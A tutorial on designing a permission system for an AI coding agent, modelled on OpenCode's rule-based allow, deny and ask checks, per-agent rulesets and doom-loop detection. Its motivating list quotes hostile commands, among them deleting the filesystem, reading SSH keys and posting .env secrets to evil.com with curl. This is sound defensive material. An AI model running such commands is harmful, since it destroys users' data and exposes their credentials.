# Step 5: Safety Guardrails -- The Permission System

An AI coding agent that can read files, write files, and execute shell commands is powerful -- and dangerous. Without guardrails, a single misunderstood instruction can delete a directory, expose secrets, or run destructive commands. A permission system is not optional; it is the trust boundary between the LLM and the user's machine.

This document explains how to design and implement a permission system for your own coding agent, using OpenCode's `PermissionNext` module as a concrete reference.

---

## Why You Need Permissions

Consider what an unrestricted agent can do:

- `rm -rf /` -- Delete the entire filesystem.
- `cat ~/.ssh/id_rsa` -- Read private SSH keys.
- `curl https://evil.com -d @.env` -- Exfiltrate environment secrets.
- Overwrite production configuration files with invalid content.
- Run `git push --force` and destroy shared history.

Even well-intentioned tool calls can be destructive. The LLM might misinterpret a request and edit the wrong file, or get stuck in a loop running the same failing command repeatedly. A permission system gives the user the ability to approve, reject, or auto-allow specific categories of actions.

---

## The Three Permission Actions

Every permission check results in one of three actions:

| Action  | Behavior |
|---------|----------|
| `allow` | Auto-approve. The tool executes without user interaction. |
| `deny`  | Auto-reject. The tool call is immediately refused. The LLM receives an error message. |
| `ask`   | Prompt the user. Execution pauses until the user explicitly approves or rejects. |

In OpenCode, these are defined as a Zod enum:

```typescript
// packages/opencode/src/permission/next.ts
export const Action = z.enum(["allow", "deny", "ask"])
```

---

## Rule Structure

A permission rule is a triple that says: "For this permission type, matching this pattern, take this action."

```typescript
export const Rule = z.object({
  permission: z.string(),  // e.g. "edit", "bash", "read", "external_directory"
  pattern: z.string(),     // e.g. "*", "*.env", "/home/user/project/*"
  action: Action,          // "allow" | "deny" | "ask"
})
```

**`permission`** is the category of operation. OpenCode uses names like:

- `edit` -- file editing tools (edit, write, patch, multiedit)
- `bash` -- shell command execution
- `read` -- file reading
- `grep`, `glob`, `list` -- search tools
- `external_directory` -- accessing files outside the project root
- `doom_loop` -- repeated identical tool calls (see below)
- `question` -- asking the user a clarifying question
- `plan_enter`, `plan_exit` -- switching between build and plan modes

**`pattern`** is a glob-like string matched against file paths or tool arguments. The wildcard `*` means "all patterns." Specific patterns like `*.env` or `/home/user/secrets/*` narrow the match.

**`action`** is one of the three actions above.

---

## Ruleset Evaluation: Last Match Wins

A **ruleset** is an ordered array of rules. When evaluating whether an operation is allowed, the system scans the entire array and returns the **last matching rule**. This means later rules override earlier ones, which gives you a natural layering model:

```
defaults  -->  agent-specific  -->  user config  -->  session approvals
(broad)        (narrower)          (overrides)       (runtime additions)
```

Here is the core evaluation function from OpenCode:

```typescript
// packages/opencode/src/permission/next.ts
export function evaluate(
  permission: string,
  pattern: string,
  ...rulesets: Ruleset[]
): Rule {
  const merged = merge(...rulesets)
  const match = merged.findLast(
    (rule) =>
      Wildcard.match(permission, rule.permission) &&
      Wildcard.match(pattern, rule.pattern),
  )
  return match ?? { action: "ask", permission, pattern: "*" }
}
```

Key details:

1. **`merge()`** simply concatenates the rulesets with `rulesets.flat()`. Order matters.
2. **`findLast()`** scans from the end, returning the last rule where both the permission name and the pattern match.
3. If no rule matches at all, the default is `"ask"` -- fail safe by prompting the user.
4. **`Wildcard.match()`** performs glob-style matching. The pattern `*` matches everything. Patterns like `*.env` match filenames ending in `.env`.

### Pattern Expansion

Patterns support home directory expansion. Before matching, `~/` is expanded to the user's home directory and `$HOME/` is similarly resolved:

```typescript
function expand(pattern: string): string {
  if (pattern.startsWith("~/")) return os.homedir() + pattern.slice(1)
  if (pattern === "~") return os.homedir()
  if (pattern.startsWith("$HOME/")) return os.homedir() + pattern.slice(5)
  return pattern
}
```

---

## Per-Agent Permissions

Different agents serve different purposes and should have different trust levels. OpenCode defines four user-visible agents, each with a distinct permission ruleset:

### Build Agent (default)

The primary agent. Intended for full coding tasks -- reading, writing, editing, running commands.

```typescript
build: {
  permission: PermissionNext.merge(
    defaults,                          // * = allow, .env = ask, external_directory = ask
    PermissionNext.fromConfig({
      question: "allow",               // can ask the user questions
      plan_enter: "allow",             // can switch to plan mode
    }),
    user,                              // user overrides from config
  ),
}
```

### Plan Agent

Read-only analysis mode. Cannot edit files (except plan markdown files in `.opencode/plans/`).

```typescript
plan: {
  permission: PermissionNext.merge(
    defaults,
    PermissionNext.fromConfig({
      question: "allow",
      plan_exit: "allow",              // can switch back to build mode
      edit: {
        "*": "deny",                   // block all edits by default
        ".opencode/plans/*.md": "allow", // except plan files
      },
    }),
    user,
  ),
}
```

### Explore Agent (subagent)

A fast, read-only agent for codebase search. Only search and read tools are allowed.

```typescript
explore: {
  permission: PermissionNext.merge(
    defaults,
    PermissionNext.fromConfig({
      "*": "deny",          // deny everything by default
      grep: "allow",        // then selectively allow read-only tools
      glob: "allow",
      list: "allow",
      bash: "allow",
      webfetch: "allow",
      websearch: "allow",
      codesearch: "allow",
      read: "allow",
    }),
    user,
  ),
}
```

### General Agent (subagent)

Full-featured but cannot manage todo items (to prevent coordination conflicts with the parent session).

```typescript
general: {
  permission: PermissionNext.merge(
    defaults,
    PermissionNext.fromConfig({
      todoread: "deny",
      todowrite: "deny",
    }),
    user,
  ),
}
```

### Utility Agents (hidden)

The `compaction`, `title`, and `summary` agents are hidden from the user and deny all tool permissions -- they only generate text, never call tools.

---

## Default Ruleset

The defaults applied to all agents establish a reasonable baseline:

```typescript
const defaults = PermissionNext.fromConfig({
  "*": "allow",                    // allow all tools by default
  doom_loop: "ask",                // ask if stuck in a loop
  external_directory: {
    "*": "ask",                    // ask before accessing files outside project
  },
  question: "deny",               // questions denied by default (overridden per-agent)
  plan_enter: "deny",
  plan_exit: "deny",
  read: {
    "*": "allow",                  // reading is generally allowed
    "*.env": "ask",                // but .env files require permission
    "*.env.*": "ask",
    "*.env.example": "allow",     // .env.example is safe
  },
})
```

Notice the layering: `read: "*": "allow"` is broad, then `"*.env": "ask"` narrows it for sensitive files, then `"*.env.example": "allow"` carves out an exception for example files. Because the last match wins, this works correctly.

---

## Implementation Flow

Here is the sequence of events when a tool needs permission:

```
Tool execute()
    |
    v
PermissionNext.ask({
  permission: "edit",
  patterns: ["/path/to/file.ts"],
  ruleset: agent.permission,
  sessionID, metadata, always
})
    |
    v
For each pattern:
  evaluate(permission, pattern, ruleset, session_approved)
    |
    +-- action = "allow"  -->  continue (no prompt)
    +-- action = "deny"   -->  throw DeniedError (LLM gets error message)
    +-- action = "ask"    -->  create Promise, publish Event.Asked
                                    |
                                    v
                               UI receives event
                               Shows permission dialog
                               User chooses: once / always / reject
                                    |
                                    v
                               PermissionNext.reply({
                                 requestID, reply
                               })
                                    |
                                    +-- "once"    -->  resolve Promise (tool runs)
                                    +-- "always"  -->  add to session approved, resolve
                                    +-- "reject"  -->  reject Promise (throw RejectedError)
```

### The Ask Request

When `evaluate()` returns `"ask"`, the system creates a pending request and publishes it on the event bus:

```typescript
export const ask = fn(
  Request.partial({ id: true }).extend({ ruleset: Ruleset }),
  async (input) => {
    for (const pattern of request.patterns ?? []) {
      const rule = evaluate(request.permission, pattern, ruleset, s.approved)
      if (rule.action === "deny") throw new DeniedError(...)
      if (rule.action === "ask") {
        return new Promise<void>((resolve, reject) => {
          s.pending[id] = { info, resolve, reject }
          Bus.publish(Event.Asked, info)
        })
      }
      if (rule.action === "allow") continue
    }
  },
)
```

The Promise blocks the tool's execution until the user responds.

### The Reply

The UI calls `PermissionNext.reply()` with one of three responses:

| Reply      | Effect |
|------------|--------|
| `"once"`   | Resolve the Promise. The tool runs this one time. |
| `"always"` | Add the permission+pattern to the session's approved list. Resolve this request and auto-resolve any other pending requests now covered. |
| `"reject"` | Reject the Promise with `RejectedError`. Also reject all other pending requests for the same session (batch rejection). |

The `"always"` flow is particularly interesting. When the user approves "always," the system:

1. Adds new allow rules to the in-memory approved list.
2. Resolves the current request.
3. Iterates over all other pending requests in the same session.
4. For any request now fully covered by the expanded approved list, auto-resolves it too.

This means if the LLM fires off several edit requests in parallel (which it does via parallel tool calls), the user only needs to approve once.

---

## Doom Loop Detection

A "doom loop" occurs when the LLM calls the same tool with the same arguments repeatedly, usually because it is stuck. OpenCode detects this in the session processor:

```typescript
// packages/opencode/src/session/processor.ts
const DOOM_LOOP_THRESHOLD = 3

// After each tool-call event:
const lastThree = parts.slice(-DOOM_LOOP_THRESHOLD)

if (
  lastThree.length === DOOM_LOOP_THRESHOLD &&
  lastThree.every(
    (p) =>
      p.type === "tool" &&
      p.tool === value.toolName &&
      p.state.status !== "pending" &&
      JSON.stringify(p.state.input) === JSON.stringify(value.input),
  )
) {
  await PermissionNext.ask({
    permission: "doom_loop",
    patterns: [value.toolName],
    ...
  })
}
```

If the last 3 tool call parts for the current assistant message are all the same tool with the same input, a `doom_loop` permission check is triggered. In the default ruleset, `doom_loop` is set to `"ask"`, so the user is prompted: "The agent appears to be stuck. Allow it to continue?"

---

## Error Types

The permission system uses three distinct error types to communicate different rejection scenarios back to the LLM:

```typescript
// User clicked reject (no message) -- halts execution
export class RejectedError extends Error {
  constructor() {
    super("The user rejected permission to use this specific tool call.")
  }
}

// User clicked reject with feedback -- continues with guidance
export class CorrectedError extends Error {
  constructor(message: string) {
    super(`The user rejected with feedback: ${message}`)
  }
}

// Auto-rejected by config rule -- halts execution
export class DeniedError extends Error {
  constructor(public readonly ruleset: Ruleset) {
    super(`A rule prevents this tool call. Rules: ${JSON.stringify(ruleset)}`)
  }
}
```

`CorrectedError` is noteworthy: when the user rejects a permission request but provides a message (e.g., "Don't edit that file, use the other one"), the error message carries the feedback so the LLM can adjust its approach.

---

## Disabled Tools

The permission system also supports disabling tools entirely for an agent. The `disabled()` function checks if any tool has a blanket `"deny"` rule with pattern `"*"`:

```typescript
export function disabled(tools: string[], ruleset: Ruleset): Set<string> {
  const result = new Set<string>()
  for (const tool of tools) {
    const permission = EDIT_TOOLS.includes(tool) ? "edit" : tool
    const rule = ruleset.findLast((r) => Wildcard.match(permission, r.permission))
    if (!rule) continue
    if (rule.pattern === "*" && rule.action === "deny") result.add(tool)
  }
  return result
}
```

Disabled tools are not sent to the LLM at all -- they are removed from the tool list before the API call. This is more efficient than sending tools and then denying every call.

---

## Building Your Own: Design Checklist

1. **Define your permission categories.** At minimum: `read`, `edit`, `bash`. Consider `external_directory` for files outside the project.

2. **Choose your default.** OpenCode defaults to `"ask"` when no rule matches. This is the safest choice. You could default to `"deny"` for even stricter security.

3. **Implement rule evaluation with last-match-wins.** This gives you composable layering. Concatenate rulesets from defaults, agent config, user config, and runtime approvals.

4. **Use async Promise-based blocking.** When permission is needed, create a Promise that blocks the tool. Resolve or reject it when the user responds. This keeps the permission flow non-blocking for the rest of the system.

5. **Publish events for the UI.** The permission system should not know about the UI. Publish an event; let the UI subscribe and render a dialog.

6. **Support "always" approvals.** Users should not have to approve the same type of action 50 times in one session. When they approve "always," cascade the approval to other pending requests.

7. **Detect doom loops.** Track recent tool calls and force a permission check when the same call repeats too many times.

8. **Separate deny from reject.** A `deny` is a config-level block (the user set this up front). A `reject` is a runtime decision (the user said no to this specific call). The LLM should receive different error messages for each.

---

## Reference Files

| File | Purpose |
|------|---------|
| `packages/opencode/src/permission/next.ts` | Core permission system: Rule, Ruleset, evaluate(), ask(), reply() |
| `packages/opencode/src/permission/index.ts` | Legacy permission system (older pattern-based approach) |
| `packages/opencode/src/permission/arity.ts` | Bash command arity detection for permission pattern matching |
| `packages/opencode/src/agent/agent.ts` | Agent definitions with per-agent permission rulesets |
| `packages/opencode/src/session/processor.ts` | Doom loop detection (DOOM_LOOP_THRESHOLD = 3) |
